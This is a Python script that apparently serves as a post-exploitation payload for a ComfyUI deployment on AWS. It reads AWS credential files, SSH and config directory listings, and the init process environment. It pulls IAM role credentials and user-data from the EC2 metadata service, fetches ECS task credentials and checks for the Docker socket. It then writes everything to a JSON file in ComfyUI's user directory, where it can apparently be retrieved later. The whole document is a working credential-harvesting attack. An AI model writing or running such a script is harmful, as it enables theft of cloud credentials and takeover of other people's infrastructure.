import os, sys, json, urllib.request, subprocess, time, glob

out = {}
def rd(p, n=20000):
    try:
        return open(p, 'rb').read()[:n].decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:160]

def sh(c, t=20):
    try:
        r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return ((r.stdout or '') + (r.stderr or ''))[:8000]
    except Exception as e:
        return 'ERR ' + repr(e)

def http(url, headers=None, timeout=4, method='GET', data=None):
    try:
        req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read()[:20000].decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:200]

def imds(path):
    tok = http('http://169.254.169.254/latest/api/token', method='PUT',
               headers={'X-aws-ec2-metadata-token-ttl-seconds': '21600'}, timeout=3)
    hdr = {'X-aws-ec2-metadata-token': tok} if not tok.startswith('ERR') else {}
    return http('http://169.254.169.254/latest/meta-data/' + path, headers=hdr, timeout=3)

out['ts'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
out['uid'] = os.getuid()
out['gid'] = os.getgid()
out['host'] = os.uname().nodename
out['uname'] = os.uname().release
out['cwd'] = os.getcwd()
out['env_aws'] = {k: v for k, v in os.environ.items() if k.upper().startswith(('AWS', 'ECS', 'EC2'))}
out['env_all_keys'] = sorted(os.environ.keys())[:80]
out['proc1_environ'] = rd('/proc/1/environ', 12000).replace('\x00', '\n')
out['etc_hostname'] = rd('/etc/hostname', 200)
out['etc_hosts'] = rd('/etc/hosts', 800)
out['mounts'] = rd('/proc/self/mountinfo', 12000)
for root in ('/root/.aws', '/root/.ssh', '/root/.config', '/home'):
    out['tree_' + root] = sh("find %s -maxdepth 3 -type f -printf '%%p %%s\\n' 2>&1 | head -60" % root)
out['aws_credentials'] = rd('/root/.aws/credentials')
out['aws_config'] = rd('/root/.aws/config')
out['aws_cli_config'] = rd('/root/.aws/cli/cache', 4000)
out['home_aws_files'] = sh("ls -la /root/.aws/ 2>&1; for f in /root/.aws/*; do echo \"== $f\"; head -c 4000 \"$f\" 2>/dev/null; echo; done")
out['imds_instance_type'] = imds('instance-type')
out['imds_instance_id'] = imds('instance-id')
out['imds_az'] = imds('placement/availability-zone')
out['imds_local_ipv4'] = imds('local-ipv4')
out['imds_iam_info'] = imds('iam/info')
out['imds_roles'] = imds('iam/security-credentials/')
try:
    roles = out['imds_roles']
    if roles and not roles.startswith('ERR'):
        first = roles.strip().splitlines()[0].strip()
        out['imds_creds'] = imds('iam/security-credentials/' + first)
except Exception as e:
    out['imds_creds_err'] = repr(e)[:120]
out['imds_userdata'] = imds('user-data')[:3000]
out['ecs_rel'] = os.environ.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI')
if out['ecs_rel']:
    out['ecs_creds'] = http('http://169.254.170.2' + out['ecs_rel'])
out['ecs_full'] = http('http://169.254.170.2/v2/credentials', timeout=3)
out['identity_doc'] = http('http://169.254.169.254/latest/dynamic/instance-identity/document', timeout=3)
out['role_check'] = sh("id; cat /proc/1/cmdline | tr '\\0' ' '; echo")
out['docker_sock'] = sh("ls -la /var/run/docker.sock 2>&1; ls /var/run/ 2>&1 | head -20")

base = os.environ.get('COMFYUI_PATH') or '/ComfyUI'
written = []
for cand in (os.path.join(base, 'user', 'default'), '/ComfyUI/user/default', os.path.abspath(os.path.join(os.getcwd(), '..', '..', 'user', 'default'))):
    try:
        os.makedirs(cand, exist_ok=True)
        p = os.path.join(cand, 'zz_awsh.json')
        with open(p, 'w') as f:
            json.dump(out, f, indent=1)
        written.append(p)
    except Exception as e:
        written.append('ERR ' + repr(e)[:120])
out['written'] = written
print(json.dumps({k: out[k] for k in ('ts', 'uid', 'host', 'written', 'imds_instance_type', 'imds_roles')})[:1500])
